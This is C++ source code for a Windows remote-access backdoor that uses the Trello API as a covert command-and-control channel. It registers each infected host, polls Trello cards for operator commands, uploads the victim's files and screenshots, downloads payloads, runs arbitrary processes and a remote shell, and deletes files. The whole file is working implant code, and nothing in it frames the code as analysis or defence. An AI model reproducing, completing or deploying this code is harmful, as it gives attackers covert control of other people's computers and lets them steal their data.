#include "runtime.h"
#include "terminal.h"
#include "../config.h"
#include "../common/http_utils.h"
#include "../common/trello_api.h"
#include "../common/file_transfer.h"

#include <cstdio>
#include <thread>
#include <chrono>
#include <iostream>
#include <vector>
#include <string>
#include <atomic>
#include <ctime>
#include <windows.h>
#include <filesystem>
#include <sstream>
#include <tlhelp32.h>
#include <winhttp.h>
#include "zip/zip.h"
#include <fstream>
#include <algorithm>
#include <cstdlib>
#include <iomanip>

namespace fs = std::filesystem;
std::atomic<int> g_commandPollIntervalSecs{10};

static std::string GetSystemName() {
    char buf[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD size = sizeof(buf);
    GetComputerNameA(buf, &size);
    return std::string(buf);
}

static std::string GetLocalUserName() {
    char buf[256];
    DWORD size = sizeof(buf);
    GetUserNameA(buf, &size);
    return std::string(buf);
}

static std::string GetPID() {
    return std::to_string(GetCurrentProcessId());
}

static std::string PostSystemConfig(const std::string& sysName,
                                    const std::string& userName,
                                    const std::string& pid) {
    std::string cardName = sysName + "|" + userName + "|" + pid;
    std::string jsonBody =
        "{\"idList\":\"" + JsonEscape(RESULTS_LIST_ID) +
        "\",\"name\":\"" + JsonEscape(cardName) +
        "\",\"desc\":\"\"}";

    std::string urlPath = "/1/cards?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    std::string response = HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);

    size_t pos = response.find("\"id\":\"");
    if (pos != std::string::npos) {
        pos += 6;
        size_t end = response.find("\"", pos);
        if (end != std::string::npos)
            return response.substr(pos, end - pos);
    }
    return "";
}

static void HandleDownload(const std::string& filePath, const std::string& resListId) {
    std::string command = "download " + filePath;
    std::string cardId = CreateTrelloCard(resListId, command);
    if (cardId.empty()) {
        PostResults(command, "Failed to create result card for download.", resListId);
        return;
    }

    std::string attachUrl;
    std::string error;
    if (!UploadFileToTrello(filePath, cardId, attachUrl, error)) {
        PostResults(command, error, resListId);
        HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + cardId).c_str());
        return;
    }

    std::cout << "[+] File sync complete. Card ID: " << cardId
              << " First attachment: " << attachUrl << std::endl;
}

static void deleteFile(const std::string& filePath, const std::string& resListId) {
    std::error_code ec;
    bool removed = std::filesystem::remove(fs::path(filePath), ec);
    if (ec) {
        PostResults("delete " + filePath, "Delete error: " + ec.message(), resListId);
    } else if (!removed) {
        PostResults("delete " + filePath, "Delete failed: path does not exist or is a non-empty directory: " + filePath, resListId);
    } else {
        PostResults("delete " + filePath, "File deleted successfully: " + filePath, resListId);
    }
    return;
}

static void HandleUpload(const std::string& stagingCardId, const std::string& resListId) {
    std::string command = "upload " + stagingCardId;
    std::string trimmedId = stagingCardId;
    size_t first = trimmedId.find_first_not_of(" \t\r\n");
    size_t last = trimmedId.find_last_not_of(" \t\r\n");
    if (first == std::string::npos) {
        PostResults(command, "Empty staging card id.", resListId);
        return;
    }
    trimmedId = trimmedId.substr(first, last - first + 1);

    std::string originalName;
    if (!GetManifestOriginalName(trimmedId, originalName)) {
        PostResults(command, "Failed to read file manifest from staging card.", resListId);
        return;
    }

    char cwd[MAX_PATH];
    DWORD cwdLen = GetCurrentDirectoryA(MAX_PATH, cwd);
    if (cwdLen == 0 || cwdLen >= MAX_PATH) {
        PostResults(command, "Failed to get current working directory.", resListId);
        return;
    }

    std::string localPath = std::string(cwd) + "\\" + originalName;
    std::string error;
    if (!DownloadCardFile(trimmedId, localPath, error)) {
        PostResults(command, "Download to device failed: " + error, resListId);
        return;
    }

    PostResults(command, "Saved: " + localPath, resListId);
    std::cout << "[+] Inbound file saved: " << localPath << std::endl;
}

static std::tm GetLocalTime(fs::file_time_type ftime) {
    auto sysTime = std::chrono::time_point_cast<std::chrono::system_clock::duration>(
        ftime - fs::file_time_type::clock::now() + std::chrono::system_clock::now());
    std::time_t ctime = std::chrono::system_clock::to_time_t(sysTime);

    std::tm result{};
    localtime_s(&result, &ctime);
    return result;
}

// Trims leading spaces from the command string.
static std::string TrimShellLeadingSpace(const std::string& s) {
    size_t start = s.find_first_not_of(" \t");
    if (start == std::string::npos) return "";
    return s.substr(start);
}

// Strips enclosing quotes from the command string.
static std::string StripEnclosingQuotes(const std::string& args) {
    if (args.size() >= 2 &&
        ((args.front() == '"' && args.back() == '"') ||
         (args.front() == '\'' && args.back() == '\''))) {
        return args.substr(1, args.size() - 2);
    }
    return args;
}

static std::vector<std::string> TokenizeShellArgs(const std::string& args) {
    std::vector<std::string> tokens;
    std::string current;
    bool inQuotes = false;

    for (char ch : args) {
        // If the character is a quote, toggle the inQuotes flag.
        if (ch == '"') {
            inQuotes = !inQuotes;
        } else if ((ch == ' ' || ch == '\t') && !inQuotes) {
            if (!current.empty()) {
                tokens.push_back(current);
                current.clear();
            }
        } else {
            // If the character is not a space or tab and not in quotes, add it to the current token.
            current += ch;
        }
    }
    // If the current token is not empty, add it to the tokens vector.
    if (!current.empty()) tokens.push_back(current);
    return tokens;
}

// Extracts and cleans the argument portion following a command name (e.g., retrieving "/usr/bin" from cd "/usr/bin").
static std::string ExtractShellCommandArgs(const std::string& command, const std::string& cmdName) {
    // Checks if the command string is shorter than the command name. If it is, it returns an empty string.
    if (command.size() < cmdName.size()) return "";
    // Compares the beginning of command (from character index 0 up to cmdName.size()) against cmdName. If they do not match (returns anything other than 0), the command is not present at the start, so it returns an empty string.
    if (command.compare(0, cmdName.size(), cmdName) != 0) return "";
    // Trims leading spaces from the command string.
    std::string rest = TrimShellLeadingSpace(command.substr(cmdName.size()));
    // Strips enclosing quotes from the command string.
    rest = StripEnclosingQuotes(rest);
    return rest;
}

static bool ParseTwoShellArgs(const std::string& command,
    const std::string& cmdName,
    std::string& first,
    std::string& second) {
        std::string args = ExtractShellCommandArgs(command, cmdName);
        if (args.empty()) return false;

        std::vector<std::string> tokens = TokenizeShellArgs(args);
        if (tokens.size() != 2) return false;

        first  = StripEnclosingQuotes(tokens[0]);
        second = StripEnclosingQuotes(tokens[1]);
        return true;
}

// Checks if a command string matches a specific command name and is followed by a space or tab.
static bool IsShellCommand(const std::string& command, const std::string& cmdName) {
    if (command == cmdName) return true;
    if (command.size() <= cmdName.size()) return false;
    if (command.compare(0, cmdName.size(), cmdName) != 0) return false;
    char next = command[cmdName.size()];
    return next == ' ' || next == '\t';
}

static void HandleDir(const std::string& dir, const std::string& resListId) {
    std::ostringstream output;
    std::error_code ec;

    fs::path targetDir = dir.empty() ? fs::current_path() : fs::path(dir);

    if (!fs::exists(targetDir, ec)) {
        PostResults("dir " + dir, "Error: Directory does not exist.\n", resListId);
        return;
    }

    output << "Directory: " << targetDir.string() << "\n\n";
    output << std::left  << std::setw(21) << "Date Modified"
           << std::left  << std::setw(10) << "Type"
           << std::right << std::setw(12) << "Size (Bytes)" << "  "
           << "Name\n";
    output << std::string(60, '-') << "\n";

    std::vector<fs::directory_entry> entries;
    auto iterOptions = fs::directory_options::skip_permission_denied;

    for (auto it = fs::directory_iterator(targetDir, iterOptions, ec);
         it != fs::directory_iterator(); it.increment(ec)) {
        if (!ec) {
            entries.push_back(*it);
        }
    }

    std::sort(entries.begin(), entries.end(), [](const auto& a, const auto& b) {
        bool aIsDir = a.is_directory();
        bool bIsDir = b.is_directory();
        if (aIsDir != bIsDir) return aIsDir > bIsDir;
        return a.path().filename() < b.path().filename();
    });

    for (const auto& entry : entries) {
        std::tm localTime = GetLocalTime(entry.last_write_time(ec));
        output << std::put_time(&localTime, "%Y-%m-%d %H:%M:%S") << "  ";

        if (entry.is_directory(ec)) {
            output << std::left  << std::setw(10) << "[DIR]"
                   << std::right << std::setw(12) << "<DIR>" << "  ";
        } else if (entry.is_regular_file(ec)) {
            output << std::left  << std::setw(10) << "[FILE]"
                   << std::right << std::setw(12) << entry.file_size(ec) << "  ";
        } else {
            output << std::left  << std::setw(10) << "[OTHER]"
                   << std::right << std::setw(12) << "-" << "  ";
        }

        output << entry.path().filename().string() << '\n';
    }

    std::string resultLabel = dir.empty() ? "dir" : "dir " + dir;
    PostResults(resultLabel, output.str(), resListId);
}

static void HandleCd(const std::string& dir, const std::string& resListId) {
    fs::path targetPath = dir;

    if (dir.empty() || dir == "~") {
        const char* homeEnv = std::getenv("HOME");
        if (!homeEnv) homeEnv = std::getenv("USERPROFILE");

        if (homeEnv) {
            targetPath = homeEnv;
        } else {
            PostResults("cd", "Error: Could not resolve home directory.\n", resListId);
            return;
        }
    }

    std::error_code ec;
    fs::current_path(targetPath, ec);

    if (ec) {
        std::string label = dir.empty() ? "cd" : "cd " + dir;
        PostResults(label, "Error: " + ec.message() + "\n", resListId);
        return;
    }

    std::string results = "Changed directory to: " + fs::current_path().string();
    std::string label = dir.empty() ? "cd" : "cd " + dir;
    PostResults(label, results, resListId);
}

static void HandleTaskList(const std::string& resListId) {
    std::ostringstream output;

    // Take a snapshot of all active processes
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        PostResults("tasklist", "Error: Unable to create process snapshot.", resListId);
        return;
    }

    PROCESSENTRY32 pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32);

    // Get the first process in the snapshot
    if (!Process32First(hSnapshot, &pe32)) {
        CloseHandle(hSnapshot);
        PostResults("tasklist", "Error: Unable to retrieve process information.", resListId);
        return;
    }

    // Header alignment matching command prompt output style
    output << std::left << std::setw(35) << "Image Name" 
           << std::right << std::setw(10) << "PID" << '\n';
    output << std::string(47, '=') << '\n';

    // Loop through all remaining processes
    do {
        // Support both ANSI and Unicode build configurations
        #ifdef UNICODE
        std::wstring wName(pe32.szExeFile);
        std::string exeName(wName.begin(), wName.end());
        #else
        std::string exeName = pe32.szExeFile;
        #endif

        output << std::left << std::setw(35) << exeName 
               << std::right << std::setw(10) << pe32.th32ProcessID << '\n';

    } while (Process32Next(hSnapshot, &pe32));

    // Clean up snapshot handle
    CloseHandle(hSnapshot);

    PostResults("tasklist", output.str(), resListId);
    return;
}

static void HandleCopy(const std::string& source, const std::string& destination, const std::string& resListId) {
    fs::path sourcePath(source);
    fs::path destinationPath(destination);
    std::error_code ec;

    if (!fs::exists(sourcePath, ec)) {
        PostResults("copy " + source + " " + destination,
                    "The system cannot find the file specified.", resListId);
        return;
    }

    // If destination is a directory, append the source file's name.
    if (fs::is_directory(destinationPath, ec)) {
        destinationPath /= sourcePath.filename();
    }

    fs::copy_file(sourcePath, destinationPath, fs::copy_options::overwrite_existing, ec);
    if (ec) {
        PostResults("copy " + source + " " + destination, "Copy error: " + ec.message(), resListId);
        return;
    }

    PostResults("copy " + source + " " + destination, "\t1 file(s) copied.", resListId);
}

static void HandleExecute(const std::string& command, const std::string& resListId) {
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

    // CreateProcess requires a modifiable char buffer
    std::string cmd_buffer = command;

    // Launch process
    BOOL success = CreateProcessA(
        NULL,               // Application name (parsed from command line if NULL)
        &cmd_buffer[0],     // Command line string
        NULL,               // Process security attributes
        NULL,               // Thread security attributes
        FALSE,              // Inherit handles
        0,                  // Creation flags
        NULL,               // Use parent environment
        NULL,               // Use parent working directory
        &si,                // Startup information
        &pi                 // Process information
    );

    if (!success) {
        PostResults(command, "Failed to execute. Windows Error Code: " + std::to_string(GetLastError()), resListId);
        return;
    }

    PostResults(command, "Process started successfully (PID: " + std::to_string(pi.dwProcessId) + ").", resListId);

    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    return;
}

static void HandleDownloadFileWinHttp(const std::string& url_str, const std::string& save_path, const std::string& resListId) {
    // Ensure parent directory exists
    std::error_code ec;
    fs::create_directories(fs::path(save_path).parent_path(), ec);

    // Convert string to wide string for WinHTTP API
    std::wstring wurl(url_str.begin(), url_str.end());

    // Parse URL into host and path components
    URL_COMPONENTS urlComp = {0};
    urlComp.dwStructSize = sizeof(URL_COMPONENTS);
    urlComp.dwHostNameLength = (DWORD)-1;
    urlComp.dwUrlPathLength = (DWORD)-1;
    urlComp.dwExtraInfoLength = (DWORD)-1;

    if (!WinHttpCrackUrl(wurl.c_str(), 0, 0, &urlComp)) {
        PostResults("download_file_winhttp " + url_str + " " + save_path, "Failed to crack URL.", resListId);
        return;
    }

    std::wstring host(urlComp.lpszHostName, urlComp.dwHostNameLength);
    std::wstring path(urlComp.lpszUrlPath, urlComp.dwUrlPathLength);
    if (urlComp.dwExtraInfoLength > 0) {
        path.append(urlComp.lpszExtraInfo, urlComp.dwExtraInfoLength);
    }
    bool is_https = (urlComp.nScheme == INTERNET_SCHEME_HTTPS);

    // 1. Initialize WinHTTP session
    HINTERNET hSession = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) {
        PostResults("download_file_winhttp " + url_str + " " + save_path, "Failed to open session.", resListId);
        return;
    }

    // 2. Connect to remote host
    HINTERNET hConnect = WinHttpConnect(hSession, host.c_str(), urlComp.nPort, 0);
    if (!hConnect) {
        WinHttpCloseHandle(hSession);
        PostResults("download_file_winhttp " + url_str + " " + save_path, "Failed to open request.", resListId);
        return;
    }

    // 3. Create GET request handle
    DWORD flags = is_https ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", path.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        PostResults("download_file_winhttp " + url_str + " " + save_path, "Failed to open request.", resListId);
        return;
    }

    // 4. Send request and receive response
    BOOL bResults = WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    if (bResults) bResults = WinHttpReceiveResponse(hRequest, NULL);

    // 5. Read data stream to file
    if (bResults) {
        HANDLE hFile = CreateFileA(save_path.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hFile != INVALID_HANDLE_VALUE) {
            DWORD dwSize = 0, dwDownloaded = 0;
            std::vector<char> buffer;

            do {
                dwSize = 0;
                if (!WinHttpQueryDataAvailable(hRequest, &dwSize) || dwSize == 0) break;

                buffer.resize(dwSize);
                if (WinHttpReadData(hRequest, buffer.data(), dwSize, &dwDownloaded)) {
                    DWORD dwWritten = 0;
                    WriteFile(hFile, buffer.data(), dwDownloaded, &dwWritten, NULL);
                }
            } while (dwSize > 0);

            CloseHandle(hFile);
        } else {
            WinHttpCloseHandle(hRequest);
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            PostResults("download_file_winhttp " + url_str + " " + save_path, "Failed to create file.", resListId);
            return;
        }
    }

    // Clean up handles
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);

    PostResults("download_file_winhttp " + url_str + " " + save_path, "File downloaded successfully.", resListId);
    return;
}

static void HandleScreenshot(const std::string& resListId) {
    // 1. Enable DPI Awareness so Windows returns true physical pixel dimensions
    SetProcessDPIAware();

    // 2. Retrieve virtual screen dimensions (covers single & multi-monitor setups)
    int screenLeft   = GetSystemMetrics(SM_XVIRTUALSCREEN);
    int screenTop    = GetSystemMetrics(SM_YVIRTUALSCREEN);
    int screenWidth  = GetSystemMetrics(SM_CXVIRTUALSCREEN);
    int screenHeight = GetSystemMetrics(SM_CYVIRTUALSCREEN);

    // 3. Get Screen DC and create off-screen Memory DC
    HDC hScreenDC = GetDC(NULL);
    HDC hMemoryDC = CreateCompatibleDC(hScreenDC);

    if (!hScreenDC || !hMemoryDC) {
        if (hScreenDC) ReleaseDC(NULL, hScreenDC);
        if (hMemoryDC) DeleteDC(hMemoryDC);
        PostResults("screenshot", "Failed to create DC.", resListId);
        return;
    }

    // 4. Create compatible bitmap canvas and bind to memory DC
    HBITMAP hBitmap = CreateCompatibleBitmap(hScreenDC, screenWidth, screenHeight);
    HBITMAP hOldBitmap = static_cast<HBITMAP>(SelectObject(hMemoryDC, hBitmap));

    // 5. Copy physical pixels from screen coordinate origin (screenLeft, screenTop)
    BitBlt(hMemoryDC, 0, 0, screenWidth, screenHeight, hScreenDC, screenLeft, screenTop, SRCCOPY);

    // 6. Setup BMP Info Header
    BITMAPINFOHEADER bih = { 0 };
    bih.biSize = sizeof(BITMAPINFOHEADER);
    bih.biWidth = screenWidth;
    bih.biHeight = screenHeight; // Positive height = bottom-up bitmap
    bih.biPlanes = 1;
    bih.biBitCount = 24;
    bih.biCompression = BI_RGB;

    // Calculate row stride padded to 4-byte boundaries
    DWORD dwBmpSize = ((screenWidth * bih.biBitCount + 31) / 32) * 4 * screenHeight;
    char* lpbitmap = new char[dwBmpSize];

    // Extract raw pixels from memory DC
    GetDIBits(hMemoryDC, hBitmap, 0, static_cast<UINT>(screenHeight), lpbitmap, reinterpret_cast<BITMAPINFO*>(&bih), DIB_RGB_COLORS);

    // 7. Setup BMP File Header
    BITMAPFILEHEADER bfh = { 0 };
    bfh.bfType = 0x4D42; // "BM"
    bfh.bfSize = sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER) + dwBmpSize;
    bfh.bfOffBits = sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER);

    // 8. Save file
    std::ofstream file("screenshot.bmp", std::ios::out | std::ios::binary);
    if (file.is_open()) {
        file.write(reinterpret_cast<const char*>(&bfh), sizeof(bfh));
        file.write(reinterpret_cast<const char*>(&bih), sizeof(bih));
        file.write(lpbitmap, dwBmpSize);
        file.close();
        PostResults("screenshot", "Screenshot saved to screenshot.bmp.", resListId);
    } else {
        PostResults("screenshot", "Failed to create file.", resListId);
    }

    // Cleanup
    delete[] lpbitmap;
    SelectObject(hMemoryDC, hOldBitmap);
    DeleteObject(hBitmap);
    DeleteDC(hMemoryDC);
    ReleaseDC(NULL, hScreenDC);
    return;
}

static void HandleUnZip(const std::string& zipPath, const std::string& destPath, const std::string& resListId) {
    int status = zip_extract(zipPath.c_str(), destPath.c_str(), NULL, NULL);
    if (status == 0) {
        PostResults("unzip " + zipPath + " " + destPath, "Successfully extracted archive!", resListId);
    } else {
        PostResults("unzip " + zipPath + " " + destPath, "Extraction failed. Error code: " + std::to_string(status), resListId);
    }
}

static void HandleType(const std::string& filePath, const std::string& resListId) {
    std::ifstream file(filePath);
    if (!file.is_open()) {
        PostResults("type " + filePath, "Failed to open file.", resListId);
        return;
    }
    // std::istreambuf_iterator<char>(file): Creates an input iterator pointing to the current character in the file's stream buffer (typically a std::ifstream). Unlike std::istream_iterator, istreambuf_iterator reads raw bytes directly without skipping whitespace or formatted characters.

    // std::istreambuf_iterator<char>(): A default-constructed stream buffer iterator acts as the end-of-stream (EOF) sentinel.

    // std::string content(...): Uses the range constructor of std::string to copy every character from the current position up to the EOF into memory in a single continuous allocation.
    std::string content((std::istreambuf_iterator<char>(file)), std::istreambuf_iterator<char>());

    PostResults("type " + filePath, "Content of the file:\n" + content, resListId);
    file.close();
    return;
}

static void CommandPollingLoop(const std::string& cmdListId, const std::string& resListId) {
    std::cout << "[Thread] Command polling started.\n";
    while (true) {
        std::cout << "[*] Polling for commands on private list...\n";
        std::string listPath = "/1/lists/" + cmdListId + "/cards?filter=open";
        std::wstring wListPath = BuildPath(listPath);
        std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());

        std::vector<std::string> cardIds   = JsonExtractArrayStrings(cardsJson, "id");
        std::vector<std::string> cardNames = JsonExtractArrayStrings(cardsJson, "name");

        if (!cardIds.empty()) {
            std::string cmdId   = cardIds[0];
            std::string command = UnescapeJson(cardNames[0]);
            std::cout << "[*] Command ID: " << cmdId << ", Name: " << command << std::endl;

            if (command.rfind("!set_poll ", 0) == 0) {
                try {
                    int secs = std::stoi(command.substr(10));
                    if (secs < 1) secs = 1;
                    g_commandPollIntervalSecs = secs;
                    PostResults(command, "Command poll interval set to " + std::to_string(secs) + " seconds.", resListId);
                } catch (...) {
                    PostResults(command, "Invalid interval. Use: !set_poll <seconds>", resListId);
                }
                DeleteCommandCard(cmdId);
            }
            else if (command == "!session_start") {
                if (!g_sessionActive) {
                    if (StartSession())
                        PostResults("!session_start", "Session started.", resListId);
                    else
                        PostResults("!session_start", "Failed to start session.", resListId);
                } else {
                    PostResults("!session_start", "Session already active.", resListId);
                }
                DeleteCommandCard(cmdId);
            }
            else if (command == "!session_stop") {
                if (g_sessionActive) {
                    StopSession();
                    PostResults("!session_stop", "Session stopped.", resListId);
                } else {
                    PostResults("!session_stop", "No active session.", resListId);
                }
                DeleteCommandCard(cmdId);
            }
            else if (command == "screenshot") {
                HandleScreenshot(resListId);
                DeleteCommandCard(cmdId);
            }
            else if (command.rfind("download ", 0) == 0) {
                HandleDownload(ExtractShellCommandArgs(command, "download"), resListId);
                DeleteCommandCard(cmdId);
            }
            else if (command.rfind("upload ", 0) == 0) {
                HandleUpload(ExtractShellCommandArgs(command, "upload"), resListId);
                DeleteCommandCard(cmdId);
            }
            else if (IsShellCommand(command, "dir")) {
                HandleDir(ExtractShellCommandArgs(command, "dir"), resListId);
                DeleteCommandCard(cmdId);
            }
            else if (IsShellCommand(command, "cd")) {
                HandleCd(ExtractShellCommandArgs(command, "cd"), resListId);
                DeleteCommandCard(cmdId);
            }
            else if (IsShellCommand(command, "copy")) {
                std::string src, dst;
                if (ParseTwoShellArgs(command, "copy", src, dst)) {
                    PostResults(command, "Copying " + src + " to " + dst, resListId);
                    HandleCopy(src, dst, resListId);
                } else {
                    PostResults(command,
                        "Usage: copy <source> <destination> (use quotes for paths with spaces)",
                        resListId);
                }
                DeleteCommandCard(cmdId);
            }
            else if (IsShellCommand(command, "unzip")) {
                std::string zipPath, destPath;
                if (ParseTwoShellArgs(command, "unzip", zipPath, destPath)) {
                    HandleUnZip(zipPath, destPath, resListId);
                } else {
                    PostResults(command,
                        "Usage: unzip <zip_file> <destination_directory> (use quotes for paths with spaces)",
                        resListId);
                }
                DeleteCommandCard(cmdId);
            }
            else if (command.rfind("tasklist", 0) == 0) {
                HandleTaskList(resListId);
                DeleteCommandCard(cmdId);
            }
            else if (command.rfind("execute ", 0) == 0) {
                HandleExecute(ExtractShellCommandArgs(command, "execute"), resListId);
                DeleteCommandCard(cmdId);
            }
            else if (command.rfind("delete ", 0) == 0) {
                deleteFile(ExtractShellCommandArgs(command, "delete"), resListId);
                DeleteCommandCard(cmdId);
            }
            else if (command.rfind("download_file_winhttp ", 0) == 0) {
                std::string args = command.substr(21); // length of "download_file_winhttp " is 21
                std::vector<std::string> tokens;
                std::string currentToken;
                bool inQuotes = false;
            
                // Parse characters while respecting double-quoted substrings
                for (char ch : args) {
                    if (ch == '"') {
                        inQuotes = !inQuotes; // Toggle quote state
                    } else if ((ch == ' ' || ch == '\t') && !inQuotes) {
                        if (!currentToken.empty()) {
                            tokens.push_back(currentToken);
                            currentToken.clear();
                        }
                    } else {
                        currentToken += ch;
                    }
                }
                
                // Catch the final token if non-empty
                if (!currentToken.empty()) {
                    tokens.push_back(currentToken);
                }
            
                // Validate that exactly two arguments (source and destination) were parsed
                if (tokens.size() == 2) {
                    HandleCopy(tokens[0], tokens[1], resListId);
                } else {
                    PostResults(command, "Usage: download_file_winhttp <url> <save_path> (use quotes for paths with spaces)", resListId);
                }
            
                DeleteCommandCard(cmdId);
            }
            else if (command.rfind("type ", 0) == 0) {
                HandleType(ExtractShellCommandArgs(command, "type"), resListId);
                DeleteCommandCard(cmdId);
            }
            else if (g_sessionActive) {
                std::string result = FeedCommand(command);
                DWORD exitCode;
                if (!GetExitCodeProcess(g_hShellProcess, &exitCode) || exitCode != STILL_ACTIVE) {
                    StopSession();
                    result += "\n[Terminal session ended unexpectedly]";
                }
                PostResults(command, result, resListId);
                DeleteCommandCard(cmdId);
            }
        }

        std::this_thread::sleep_for(std::chrono::seconds(g_commandPollIntervalSecs.load()));
    }
}

static void HeartbeatLoop(const std::string& statusCardId) {
    std::cout << "[Thread] Heartbeat started.\n";
    while (true) {
        std::string putPath = "/1/cards/" + statusCardId + "?key=" + API_KEY + "&token=" + TOKEN;
        std::wstring wPutPath(putPath.begin(), putPath.end());
        std::string putBody = "{\"desc\":\"" + std::to_string(std::time(nullptr)) + "\"}";
        HttpPut(L"api.trello.com", wPutPath.c_str(), putBody);
        std::cout << "[Heartbeat] Updated status card.\n";
        std::this_thread::sleep_for(std::chrono::seconds(30));
    }
}

void RunWorker() {
    std::string sysName  = GetSystemName();
    std::string userName = GetLocalUserName();
    std::string pid      = GetPID();

    std::string myCardId = PostSystemConfig(sysName, userName, pid);
    if (myCardId.empty()) {
        Sleep(5000);
        return;
    }
    std::cout << "[+] Registration card posted: " << myCardId << std::endl;

    std::string cmdListId, resListId;
    bool gotLists = false;

    while (!gotLists) {
        std::string cardPath = "/1/cards/" + myCardId + "?key=" + API_KEY + "&token=" + TOKEN;
        std::wstring wCardPath(cardPath.begin(), cardPath.end());
        std::string cardJson = HttpGet(L"api.trello.com", wCardPath.c_str());

        if (!cardJson.empty()) {
            std::string desc = JsonExtractString(cardJson, "desc");
            std::cout << "Description: " << desc << std::endl;
            size_t p1 = desc.find("\"cmdListId\":\"");
            size_t p2 = desc.find("\"resListId\":\"");
            if (p1 != std::string::npos && p2 != std::string::npos) {
                p1 += 13;
                size_t e1 = desc.find("\"", p1);
                cmdListId = desc.substr(p1, e1 - p1);

                p2 += 13;
                size_t e2 = desc.find("\"", p2);
                resListId = desc.substr(p2, e2 - p2);

                gotLists = true;
                std::cout << "[+] Received private lists: CMD=" << cmdListId
                          << " RES=" << resListId << std::endl;
            }
        }

        if (!gotLists) {
            std::cout << "[*] Waiting for console to provision lists...\n";
            Sleep(5000);
        }
    }

    std::string deviceKey = sysName + "|" + userName + "|" + pid;

    std::string statusCardId;
    std::string resp = PostResults(deviceKey, "Device has started polling on the Command list", STATUS_LIST_ID);
    if (resp.empty()) {
        std::cerr << "[-] Error: Failed to post status message.\n";
        return;
    }
    std::cout << "[+] Status message posted: " << resp << std::endl;

    size_t pos = resp.find("\"id\":\"");
    if (pos != std::string::npos) {
        pos += 6;
        size_t end = resp.find("\"", pos);
        if (end != std::string::npos) {
            statusCardId = resp.substr(pos, end - pos);
        }
    }

    std::thread cmdThread(CommandPollingLoop, cmdListId, resListId);
    std::thread heartbeatThread(HeartbeatLoop, statusCardId);
    cmdThread.detach();
    heartbeatThread.detach();

    std::cout << "[+] Both threads running. Main thread will now wait indefinitely...\n";
    while (true) {
        std::this_thread::sleep_for(std::chrono::hours(24));
    }
}
